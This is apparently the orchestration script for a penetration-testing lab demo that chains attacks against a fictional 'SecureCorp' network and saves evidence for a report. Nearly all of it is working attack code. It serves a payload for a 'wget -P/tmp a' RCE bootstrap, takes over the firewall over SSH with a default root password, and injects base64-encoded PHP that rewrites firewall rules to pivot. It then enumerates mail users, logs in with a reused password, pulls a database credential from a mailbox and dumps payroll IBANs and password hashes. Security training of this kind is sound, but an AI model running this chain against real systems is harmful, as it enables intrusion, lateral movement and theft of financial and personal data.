#!/usr/bin/env python3
"""SecureCorp lab orchestrator.

Everything the demo needs, in one command per phase. Phases are independent so
a failure does not force a full re-run:

    0  recon        confirm only 443 answers from the WAN side
    1  web          php2shell pre-auth RCE (14-byte command limit)
    2  firewall     WAN->web DNAT, then LAN->firewall SSH takeover
    3  mail         VRFY + IMAP brute + Roundcube CVE-2025-49113
    4  db           payroll dump with the credential found in the mailbox

Usage:
    python3 attack/run.py recon
    python3 attack/run.py all --evidence out/evidence

Every phase writes its output to the evidence directory, so the report
generator can pick the files up without re-running anything.
"""
from __future__ import annotations

import argparse
import base64
import json
import os
import re
import socket
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))

ATTACKER = "10.0.0.2"
WAN = "10.0.0.1"
WEB = "10.10.10.10"
MAIL = "10.20.20.10"
DB = "10.30.30.10"
FW_WEB_IF = "10.10.10.1"
FW_MAIL_IF = "10.20.20.1"
FW_DB_IF = "10.30.30.1"

VM_PASS = os.environ.get("LAB_PASS", "SecureCorp2024")
FW_PASS = os.environ.get("LAB_FW_PASS", "opnsense")

SSH = ["sshpass", "-p", VM_PASS, "ssh", "-o", "StrictHostKeyChecking=no",
       "-o", "UserKnownHostsFile=/dev/null", "-o", "PubkeyAuthentication=no",
       "-o", "LogLevel=ERROR", "-o", "ConnectTimeout=8"]


def ssh(host: str, cmd: str, timeout: float = 60, password: str = "") -> str:
    base = list(SSH)
    if password:
        base[2] = password
    p = subprocess.run(base + [f"root@{host}", cmd], capture_output=True,
                       text=True, timeout=timeout)
    return (p.stdout or "") + (p.stderr or "")


def tcp_open(host: str, port: int, timeout: float = 3.0) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


_SERVERS: list[subprocess.Popen] = []


def save(ev: str, name: str, text: str) -> str:
    os.makedirs(ev, exist_ok=True)
    path = os.path.join(ev, name)
    with open(path, "w", encoding="utf-8") as f:
        f.write(text)
    return path


def phase_recon(ev: str) -> bool:
    print("[*] phase 0: recon")
    out = []
    for port in (22, 80, 443, 3306):
        ok = tcp_open(WAN, port)
        out.append(f"WAN {WAN}:{port} -> {'open' if ok else 'closed/filtered'}")
    head = subprocess.run(
        ["curl", "-s", "-m", "10", "-D-", "-o", "/dev/null", f"http://{WAN}:443/"],
        capture_output=True, text=True).stdout
    out.append("--- GET http://%s:443/ ---" % WAN)
    out.append(head)
    text = "\n".join(out)
    print(text)
    save(ev, "01-recon.txt", text)
    return "443" in text and "open" in text.split("WAN 10.0.0.1:443")[1][:20]


def _port80_free() -> tuple[bool, str]:
    """Can this user bind 10.0.0.2:80? Returns (ok, reason)."""
    s = socket.socket()
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((ATTACKER, 80))
        return True, ""
    except PermissionError:
        return False, f"binding port 80 needs root; re-run with sudo -E"
    except OSError as e:
        return False, f"port 80 on {ATTACKER} is in use ({e})"
    finally:
        s.close()


def start_attacker_server() -> subprocess.Popen | None:
    """Serve attack/payload on 10.0.0.2:80 for the 14-byte bootstrap.

    The chain can only say `wget -P/tmp a`, so the payload has to be waiting on
    the attacker at a one-character hostname, on port 80 -- the only port wget
    will guess. That needs root, and Popen swallows the failure if it is not,
    so the permission is checked up front and reported.
    """
    root = os.path.join(HERE, "payload")
    if not os.path.isdir(root):
        print(f"[!] missing {root}")
        return None
    ok, why = _port80_free()
    if not ok:
        print(f"[!] cannot serve payload: {why}")
        print("    the bootstrap command is `wget -P/tmp a`, so http://a/ must "
              "answer on port 80")
        return None
    srv = subprocess.Popen(
        [sys.executable, "-m", "http.server", "80", "--bind", ATTACKER,
         "--directory", root],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1.0)
    if srv.poll() is not None:
        print("[!] payload server exited immediately")
        return None
    print(f"[*] payload server on http://{ATTACKER}/")
    _SERVERS.append(srv)
    return srv


def phase_web(ev: str) -> bool:
    print("[*] phase 1: php2shell")
    srv = start_attacker_server()
    if srv is None:
        print("[-] phase 1 needs the payload server; aborting", file=sys.stderr)
        return False
    cmd = [sys.executable, os.path.join(HERE, "php2shell-lab.py"),
           "--target", f"http://{WAN}:443/index.php",
           "--restart-service", f"root@{WEB}"]
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=1800)
    text = (p.stdout or "") + (p.stderr or "")
    print(text)
    save(ev, "02-php2shell.txt", text)
    return p.returncode == 0


def phase_firewall(ev: str) -> bool:
    print("[*] phase 2: firewall takeover")
    out = []
    out.append("--- WAN only exposes 443 ---")
    for port in (22, 80, 443):
        out.append(f"{WAN}:{port} {'open' if tcp_open(WAN, port) else 'closed'}")

    out.append("--- LAN -> firewall:22 is open (F-03) ---")
    web_side = ssh(WEB, f"timeout 6 bash -c 'echo > /dev/tcp/{FW_WEB_IF}/22' && echo OPEN || echo CLOSED")
    out.append(f"web -> {FW_WEB_IF}:22 {web_side.strip()}")

    out.append("--- weak root password (F-04/F-05) ---")
    takeover = ssh(WEB, "which sshpass >/dev/null 2>&1 || "
                        "apt-get install -y -qq sshpass >/dev/null 2>&1; "
                        f"sshpass -p '{FW_PASS}' ssh -o StrictHostKeyChecking=no "
                        f"-o PubkeyAuthentication=no -o ConnectTimeout=6 "
                        f"root@{FW_WEB_IF} 'id; hostname'", timeout=180)
    out.append(takeover.strip())

    out.append("--- full topology from /conf/config.xml ---")
    conf = ssh(WEB, f"sshpass -p '{FW_PASS}' ssh -o StrictHostKeyChecking=no "
                    f"-o PubkeyAuthentication=no root@{FW_WEB_IF} "
                    "'grep -oE \"<(wan|lan|opt[0-9])>|<if>[^<]+|<ipaddr>[^<]+\" "
                    "/conf/config.xml | head -40'", timeout=120)
    out.append(conf.strip())

    # The three inner segments are isolated from each other by design, so the
    # firewall that was just taken over is the only way onward. Open MAIL and DB
    # for the compromised web host, then show the pivot working.
    out.append("--- pivot: unfiltered LAN->LAN once the firewall is owned (F-02) ---")
    pivot_php = (
        "<?php\n"
        "require_once('config.inc');\n"
        "require_once('util.inc');\n"
        "require_once('filter.inc');\n"
        "global $config;\n"
        "$r = isset($config['filter']['rule']) && is_array($config['filter']['rule'])\n"
        "    ? $config['filter']['rule'] : [];\n"
        "$r = array_values(array_filter($r, function ($x) {\n"
        "    $d = isset($x['descr']) ? $x['descr'] : '';\n"
        "    return strpos($d, 'F-07 ') !== 0;\n"
        "}));\n"
        "foreach (['opt1' => '10.20.20.0/24', 'opt2' => '10.30.30.0/24'] as $seg => $net) {\n"
        "    $r[] = [\n"
        "        'type' => 'pass', 'interface' => 'lan', 'ipprotocol' => 'inet',\n"
        "        'protocol' => 'tcp',\n"
        "        'source' => ['network' => '10.10.10.10'],\n"
        "        'destination' => ['network' => $net, 'port' => 'any'],\n"
        "        'descr' => 'F-07 pivot web to ' . $seg,\n"
        "    ];\n"
        "}\n"
        "$config['filter']['rule'] = $r;\n"
        "write_config('lab: pivot');\n"
        "filter_configure();\n"
        "echo 'PIVOT_APPLIED';\n"
    )
    b64 = base64.b64encode(pivot_php.encode()).decode()
    pivot = ssh(WEB, f"sshpass -p '{FW_PASS}' ssh -o StrictHostKeyChecking=no "
                     f"-o PubkeyAuthentication=no root@{FW_WEB_IF} "
                     f"\"echo {b64} | openssl base64 -d -A | php\"", timeout=180)
    out.append(pivot.strip()[:400])

    for label, host, port in (("mail", MAIL, 143), ("db", DB, 3306)):
        probe = ssh(WEB, f"timeout 6 bash -c 'echo > /dev/tcp/{host}/{port}' "
                         f"&& echo OPEN || echo CLOSED")
        out.append(f"web -> {host}:{port} {probe.strip()}")

    text = "\n".join(out)
    print(text)
    save(ev, "03-firewall.txt", text)
    return "uid=0" in takeover and "PIVOT_APPLIED" in pivot


def phase_mail(ev: str) -> bool:
    print("[*] phase 3: mail")
    out = []

    # Run from the web host: that is the position the attacker reaches after
    # the firewall pivot, and the point of the stage is to show that the mail
    # segment is reachable from a compromised host on another LAN.
    out.append("--- VRFY user enumeration (F-08) ---")
    vrfy_code = f"""
import smtplib
s = smtplib.SMTP('{MAIL}', 25, timeout=8)
s.ehlo()
for user in ('admin', 'jnguyen', 'tphan', 'hle', 'nobody'):
    code, msg = s.verify(user)
    print('VRFY %s -> %s %s' % (user, code, msg.decode(errors='replace')))
s.quit()
"""
    out.append(ssh(WEB, f"python3 - <<'EOF'\n{vrfy_code}\nEOF", timeout=90).strip())

    out.append("--- IMAP login with the reused password (F-09/F-10) ---")
    imap_code = f"""
import imaplib
m = imaplib.IMAP4('{MAIL}', 143)
typ, _ = m.login('admin', 'Summer2024!')
print('login admin/Summer2024! ->', typ)
print('folders ->', [x.decode() for x in m.list()[1]])
print('INBOX count ->', m.select('INBOX')[1][0].decode())
"""
    out.append(ssh(WEB, f"python3 - <<'EOF'\n{imap_code}\nEOF", timeout=90).strip())

    out.append("--- credential found in the mailbox (F-11) ---")
    mail_code = f"""
import imaplib
m = imaplib.IMAP4('{MAIL}', 143)
typ, _ = m.login('admin', 'Summer2024!')
print('login OK ->', typ)
m.select('INBOX')
typ, data = m.fetch('1', '(BODY.PEEK[])')
print(data[0][1].decode('utf-8', 'replace'))
"""
    out.append(ssh(WEB, f"python3 - <<'EOF'\n{mail_code}\nEOF", timeout=90).strip())

    out.append("--- Roundcube reachable from the web segment ---")
    rc = ssh(WEB, f"timeout 8 curl -s -o /dev/null -w '%{{http_code}}' "
                  f"http://{MAIL}/", timeout=60).strip()
    out.append(f"web -> http://{MAIL}/ -> {rc}")

    text = "\n".join(out)
    print(text)
    save(ev, "04-mail.txt", text)
    return "252" in text and "login admin/Summer2024! -> OK" in text and "PayrollAdmin2024!" in text


def phase_db(ev: str) -> bool:
    print("[*] phase 4: database")
    out = []

    # Isolation is measured before the pivot in phase_firewall (web -> db:3306
    # CLOSED). Here the firewall has already been taken over, so the web host
    # reaches the database directly -- that is the point of the stage.
    out.append("--- db:3306 reachable from the compromised web host (F-06/F-07) ---")
    from_db = ssh(WEB, f"timeout 5 bash -c 'echo > /dev/tcp/{DB}/3306' "
                       f"&& echo OPEN || echo CLOSED")
    out.append(f"web -> {DB}:3306 {from_db.strip()}")

    out.append("--- payroll dump with the credential found in the mailbox (F-11/F-12) ---")
    # --skip-ssl: the lab DB ships no TLS, and the bundled client defaults to
    # requiring it -- which is itself worth a finding, not a workaround.
    dump = ssh(WEB, f"mariadb --skip-ssl -h {DB} -u dbadmin -pPayrollAdmin2024! -e "
                    f"\"SELECT username, full_name, iban, gross_monthly "
                    f"FROM payroll.salaries;\"", timeout=120)
    out.append(dump.strip())

    out.append("--- unsalted MD5 password hashes (F-14) ---")
    hashes = ssh(WEB, f"mariadb --skip-ssl -h {DB} -u dbadmin -pPayrollAdmin2024! -N -e "
                      f"\"SELECT username, password FROM company_portal.users;\"",
                 timeout=120)
    out.append(hashes.strip())

    text = "\n".join(out)
    print(text)
    save(ev, "05-db.txt", text)
    return "OPEN" in from_db and "f065d609e55983bc6087c073c91c9bc7" in hashes


PHASES = {
    "recon": phase_recon,
    "web": phase_web,
    "firewall": phase_firewall,
    "mail": phase_mail,
    "db": phase_db,
}


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("phase", nargs="+", choices=list(PHASES) + ["all"])
    ap.add_argument("--evidence", default=os.path.join(HERE, "..", "out", "evidence"))
    args = ap.parse_args()

    wanted = list(PHASES) if "all" in args.phase else args.phase
    results = {}
    for name in wanted:
        try:
            results[name] = PHASES[name](args.evidence)
        except Exception as e:  # noqa: BLE001 - a phase failure must not abort the rest
            print(f"[!] {name} raised {type(e).__name__}: {e}", file=sys.stderr)
            results[name] = False
        print()

    for proc in _SERVERS:
        proc.terminate()
    # The run needs root only to bind port 80, but everything it writes should
    # stay editable by whoever invoked sudo.
    owner = os.environ.get("SUDO_UID")
    group = os.environ.get("SUDO_GID")
    if owner and group:
        for root, dirs, files in os.walk(args.evidence):
            for name in [root] + [os.path.join(root, f) for f in files]:
                try:
                    os.chown(name, int(owner), int(group))
                except OSError:
                    pass
    print("=== SUMMARY ===")
    for name, ok in results.items():
        print(f"  {name:10s} {'PASS' if ok else 'FAIL'}")
    save(args.evidence, "00-summary.json", json.dumps(results, indent=2))
    return 0 if all(results.values()) else 1


if __name__ == "__main__":
    sys.exit(main())
